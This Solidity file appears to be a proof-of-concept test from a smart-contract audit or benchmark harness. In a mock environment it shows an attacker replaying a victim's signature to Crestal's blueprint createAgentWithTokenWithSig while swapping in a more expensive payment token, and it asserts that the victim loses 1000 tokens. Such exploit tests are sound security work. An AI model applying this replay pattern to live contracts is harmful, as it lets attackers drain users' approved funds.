// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L01_r2 is ExhibitHarness {
    MockERC20 expensiveToken;
    address victim;
    address attacker;
    uint256 constant VICTIM_PK = 0xA11CE;
    bytes32 constant PROJECT_ID = bytes32(uint256(0x1234));
    string constant PROPOSAL = "proposal";
    string constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);
        expensiveToken = new MockERC20();

        _setupPayments();
        _fundVictim();

        // Register watchers AFTER funding so snapshots include victim's balances.
        _measureToken(address(expensiveToken));
        _victim(victim);
        _attacker(attacker);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        bytes memory sig = _sign();
        uint256 beforeBal = expensiveToken.balanceOf(victim);

        // Attacker replays victim's signature but substitutes the expensive token.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, attacker, SERVER_URL, address(expensiveToken), sig
        );

        uint256 afterBal = expensiveToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1000e18, "victim did not pay expensive token");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(expensiveToken), 1000e18);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        expensiveToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
